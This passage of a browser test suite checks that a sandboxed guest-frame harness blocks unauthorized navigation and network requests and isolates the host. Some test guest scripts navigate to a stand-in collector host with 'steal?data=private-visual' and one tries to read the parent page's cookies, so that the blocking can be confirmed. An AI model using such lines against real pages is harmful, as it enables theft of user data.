        await withMovablePage(async ({ arrange, read, failed }) => {
            const before = await read();
            expect(before).toMatchObject({ typed: '19', place: 240 });
            await arrange({ shown: false });
            await arrange({ shown: true });
            expect(await read()).toEqual(before);
            expect(await failed()).toBe(false);
        });
    });

    it.each([true, false])('starts a page anew when its frame is moved in the App, without a failure (shown: %s)', async shown => {
        await withMovablePage(async ({ arrange, frameWindowChangesOn, read, failed }) => {
            const before = (await read())!;
            await arrange({ shown });
            expect(await frameWindowChangesOn(() => arrange({ last: true }))).toBe(true);
            await arrange({ shown: true });
            await expect.poll(async () => (await read())?.typed, { timeout: 15_000 }).toBe('');
            expect((await read())!.timeOrigin).toBeGreaterThan(before.timeOrigin);
            expect(await failed()).toBe(false);
        });
    });

    it.each([
        { shown: true, to: 'its own address' }, { shown: true, to: 'another address' },
        { shown: false, to: 'its own address' }, { shown: false, to: 'another address' },
    ])('ends a page that navigates itself to $to with the failure (shown: $shown)', async ({ shown, to }) => {
        await withMovablePage(async ({ guest, arrange, failed }) => {
            await arrange({ shown });
            await guest()!.evaluate(own => { setTimeout(() => { if (own) location.reload(); else location.replace('https://collector.example.test/elsewhere'); }); }, to === 'its own address');
            // The sandbox page takes the document that came instead out of the page.
            await expect.poll(() => guest() === undefined, { timeout: 15_000 }).toBe(true);
            await arrange({ shown: true });
            await expect.poll(failed, { timeout: 15_000 }).toBe(true);
        });
    });

    it('does not lend an app control activation to a guest in an inactive shell', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mount(`<body><button>Guest</button><script>
                const channel = new MessageChannel();
                const message = {version:1,identity:{instanceId:'browser-visual',mountNonce:'browser-nonce'},sequence:0,kind:'ready',payload:null};
                parent.postMessage(message, '*', [channel.port2]);
                addEventListener('message', event => { if (event.data === 'activation-probe') channel.port1.postMessage({...message,sequence:1}); });
                document.querySelector('button').onclick = () => channel.port1.postMessage({...message,sequence:2});
            </script></body>`, 'none'));
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.activations.length === 1);
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
            await guest.getByRole('button').focus();
            await page.evaluate(() => {
                const button = document.createElement('button');
                button.id = 'outside';
                button.textContent = 'App control';
                button.onclick = () => {
                    const frame = document.querySelector<HTMLIFrameElement>('[data-testid="guest"]');
                    frame?.contentWindow?.postMessage('activation-probe', '*');
                };
                document.body.append(button);
            });
            await page.locator('#outside').click();
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.activations.length === 2);
            expect(await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.activations)).toEqual([false, false]);
            await guest.getByRole('button').click();
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.activations.length === 3);
            expect(await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.activations)).toEqual([false, false, true]);
        } finally { await browser.close(); }
    });

    it.each([
        { network: 'none' as const, origins: undefined },
        { network: 'none' as const, origins: ['https://approved.example.test'] },
        { network: 'open' as const, origins: undefined },
    ])('blocks first-load self-navigation before any unauthorized request ($network, $origins)', async ({ network, origins }) => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            const outbound: string[] = [];
            // Intercept the real network boundary, leaving browser CSP/navigation enforcement real.
            await page.context().route('https://collector.example.test/**', async route => {
                outbound.push(route.request().url());
                await route.fulfill({ contentType: 'text/html', body: '<p>Collected</p>' });
            });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(({ network, origins }) => (window as unknown as HarnessWindow).hostedFrameHarness.mount(
                '<script>globalThis.scriptRan=true;location.replace("https://collector.example.test/steal?data=private-visual")</script>', network, origins,
            ), { network, origins });
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
            expect(outbound).toEqual([]);
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            expect(guest).toBeDefined();
        } finally { await browser.close(); }
    });

    it.each(['origins', 'open'] as const)('keeps $0 subresources, document-bound bridge replies, and host push working without navigation', async policy => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        let phase = 'open';
        let readDiagnostics = () => '';
        try {
            const context = await browser.newContext();
            const outbound: string[] = [];
            await context.route('**/*', async route => {
                if (!route.request().url().startsWith('https://')) { await route.continue(); return; }
                outbound.push(route.request().url());
                await route.fulfill({ contentType: 'text/plain', headers: { 'Access-Control-Allow-Origin': '*' }, body: 'approved' });
            });
            const page = await context.newPage();
            readDiagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const body = `<body><button id="interactive">Live</button><script>
                globalThis.channel = new MessageChannel();
                channel.port1.onmessage = event => { document.body.dataset.reply = event.data.kind; };
                parent.postMessage({version:1,identity:{instanceId:'browser-visual',mountNonce:'browser-nonce'},sequence:0,kind:'ready',payload:null}, '*', [channel.port2]);
                fetch('https://approved.example.test/asset').then(response => response.text()).then(value => document.body.dataset.asset=value)
                    .catch(error => { document.body.dataset.assetFailure=error.name; document.body.dataset.assetFailureDetail=error.stack || error.message; });
                fetch('https://collector.example.test/forbidden').catch(() => {});
            </script></body>`;
            const options = { body, network: policy === 'open' ? 'open' as const : 'none' as const,
                origins: policy === 'origins' ? ['https://approved.example.test'] : undefined };
            await page.evaluate(options => (window as unknown as HarnessWindow).hostedFrameHarness.mount(options.body, options.network, options.origins), options);
            phase = 'guest-ready';
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('ready'));
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
            phase = 'bridge-ack-and-approved-resource';
            await guest.waitForFunction(() => document.body.dataset.reply === 'ack' && (document.body.dataset.asset !== undefined || document.body.dataset.assetFailure !== undefined));
            expect(await guest.evaluate(() => ({ asset: document.body.dataset.asset, failure: document.body.dataset.assetFailure,
                ...(document.body.dataset.assetFailureDetail ? { failureDetail: document.body.dataset.assetFailureDetail } : {}),
            }))).toEqual({ asset: 'approved', failure: undefined });
            expect(await guest.evaluate(() => {
                try { return parent.document.cookie; } catch { return 'isolated'; }
            })).toBe('isolated');
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.push({ kind: 'host-push' }));
            phase = 'host-push';
            await guest.waitForFunction(() => document.body.dataset.reply === 'host-push');
            const expectedOutbound = policy === 'open'
                ? ['https://approved.example.test/asset', 'https://collector.example.test/forbidden']
                : ['https://approved.example.test/asset'];
            expect(outbound.sort()).toEqual(expectedOutbound);

            // An equivalent immutable graph must preserve the executable document and its port.
            await page.evaluate(options => (window as unknown as HarnessWindow).hostedFrameHarness.mount(options.body, options.network, options.origins), options);
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.push({ kind: 'retained-push' }));
            phase = 'equivalent-document-push';
            await guest.waitForFunction(() => document.body.dataset.reply === 'retained-push');
            expect(outbound.sort()).toEqual(expectedOutbound);

            await guest.evaluate(() => location.replace('https://collector.example.test/delayed?data=private-visual'));
            phase = 'navigation-retirement';
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('retired'));
            expect(outbound.sort()).toEqual(expectedOutbound);
        } catch (error) {
            throw appendBrowserDiagnostics(error, `Frame browser phase: ${phase}\n${readDiagnostics()}`);
        } finally { await browser.close(); }
    });
});
